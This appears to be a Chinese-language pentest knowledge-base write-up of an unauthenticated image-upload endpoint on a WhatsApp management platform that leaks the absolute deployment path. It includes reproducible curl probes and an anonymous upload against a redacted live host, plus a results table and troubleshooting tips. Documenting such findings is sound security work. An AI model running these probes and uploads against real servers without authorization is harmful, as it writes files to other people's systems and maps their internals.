# WhatsApp 管理平台 /api/claude/upload-image 零鉴权文件写入 + 绝对部署路径回显

> 归类：file-upload（零鉴权写 + 路径泄露）
> 严重度：low —— 目录/文件名均不可控、落盘物不可公网回读，且未测扩展名白名单，故不主张 command execution validation
> 同主机关联：kb#28320（同一 Express 后端的 /api/* 整族零鉴权只读路由，本条是其写面）

## 一句话结论

`POST /api/claude/upload-image` 无任何鉴权中间件，匿名 multipart 上传即写盘，并在 JSON 里**明文回显服务端绝对部署路径**：

```json
{"success":true,
 "path":"/home/<user>/apps/whatsapp-manager/server/media/claude-uploads/<uuid4>.png",
 "filename":"<uuid4>.png"}
```

目录写死 `claude-uploads/`，文件名被服务端改写为 uuid4，客户端 `filename` 与任何 folder/path 类参数都影响不了落点。

## 前置条件

- 目标 `https://wa.<domain>` 可达（本例 Cloudflare 前置，443）。
- **零凭据**：无 Cookie / Authorization / Token，常规桌面 UA 即可。
- 必须直连（`curl --noproxy '*'` 或 `requests(trust_env=False)`），走平台 mitm 代理会被改写 multipart 或直接 000。
- 需要先做 SPA 兜底基线，否则会把回落的 200 当命中。

## 步骤 0：SPA 兜底基线（必做）

```bash
H='https://wa.<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -o base.bin \
  -w 'base %{http_code} %{content_type} %{size_download}\n' "$H/api/claude/__nonexist_probe_zz9"
curl -sS -k --noproxy '*' -A "$UA" -o base2.bin \
  -w 'root %{http_code} %{content_type} %{size_download}\n' "$H/__nonexist_spa_probe_zz9"
```

本实例：两条都 `200 / text/html / 849B`（Vite SPA 回落，标题为业务系统名）。
⇒ **任何与 849B 同形同大小的 200 都不算真实路由。**

## 步骤 1：路由存在性 + 零鉴权（空 body 一发定论）

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/json' --data '' \
  -w '\n[%{http_code} %{size_download}B]\n' "$H/api/claude/upload-image"
```

本实例：

```
HTTP/2 400
content-type: application/json; charset=utf-8
x-powered-by: Express
content-length: 43

{"success":false,"error":"未上传文件"}
```

判据：`400 / 43B / application/json / x-powered-by: Express` 既不是 849B 的 SPA 回落、也不是 express 的 43B JSON 404 —— 说明**路由真实挂载，且未要求身份就进入了业务校验分支**（若挂了鉴权中间件应回 401/403）。

## 步骤 2：匿名写入

```bash
printf '\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\nIDATx\x9cc\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB`\x82' > t.png
curl -sS -k --noproxy '*' -A "$UA" \
  -H "Origin: $H" -H "Referer: $H/claude" \
  -F 'image=@t.png;filename=probe.png;type=image/png' \
  "$H/api/claude/upload-image"
```

本实例：

```
HTTP/2 200
{"success":true,
 "path":"/home/<user>/apps/whatsapp-manager/server/media/claude-uploads/<uuid4>.png",
 "filename":"<uuid4>.png"}
```

要点：
- 只有 **1 发**上传即可，勿批量刷（占盘且无收益）；
- 客户端文件名 `probe.png` 被**完全丢弃**，改用服务端 uuid4；
- 字段名是 `image`（不是 `file`）；`Origin`/`Referer` 不是门槛，只是保持常规浏览器形态。

## 步骤 3：判影响上限 —— 落盘物能否公网回读？

```bash
curl -sS -k --noproxy '*' -A "$UA" -o /dev/null \
  -w '%{http_code} %{size_download}\n' "$H/media/claude-uploads/<uuid4>.png"
```

本实例：`404 / 555B / text/html`（CF/源站 404 页）。
⇒ **盲写、无公开直链**，不构成"匿名文件托管 + 公开外链"，也没有存储型 XSS 面。

## 判据速查

| 观测 | 结论 |
|---|---|
| 空 body POST → 400/43B JSON + `x-powered-by: Express` | 路由存在且未鉴权，已进业务分支 |
| 空 body POST → 200/849B `text/html` | 是 SPA 回落，路由不存在 → 本条不成立 |
| 空 body POST → 401/403 | 有鉴权中间件 → 本条不成立 |
| 上传 200 且 `path` 落在 `server/media/claude-uploads/<uuid4>.<ext>` | 零鉴权写 + 部署根泄露成立 |
| `path` 里保留了你提交的原始 filename | 命名可控 → 需重新评估（可能升级为托管/XSS） |
| `/media/claude-uploads/<file>` 200 | 落盘物可回读 → 影响升级，需重定级 |
| `/media/claude-uploads/<file>` 404 | 盲写，维持 low |

## 常见失败原因（按排查顺序）

1. **没做 SPA 兜底基线** → 把 849B 的 `200 text/html` 当成"上传接口存在"。先跑步骤 0，任何与基线同大小的 200 一律丢弃。
2. **走了代理** → multipart 被改写 / 000 / TLS EOF。必须 `--noproxy '*'`；Python 用 `requests(trust_env=False, proxies={})`。
3. **字段名写错** → 是 `image`，不是 `file`/`upload`；写错会回到 400「未上传文件」，看起来像没漏洞。
4. **只测 GET** → 该路由只挂 POST，GET 会落到 SPA 回落，误判为不存在。
5. **以为能控制落点** → 目录写死、文件名被 uuid4 覆盖，folder/path/name 类参数无位可影响；不要按"任意文件写入"到底。
6. **把绝对路径回显当成 command execution validation** → 除非另有文件包含/解析执行链，否则只算路径泄露。

## 未验证项（复用时按需补测，注意只发必要的 1-2 发）

- 扩展名 / 内容类型白名单是否存在（本次只上传了合法 PNG，未试非图片）；
- 单文件大小与总量上限、速率限制（决定"能否占盘"）；
- `claude-uploads` 目录能否被其它路径遍历或静态路由命中（若能，则升格为文件托管）。

## 脱敏说明

- 回显路径中的系统用户名（`/home/<user>/…`）已替换为占位符；uuid4 文件名属一次性产物，保留形态即可。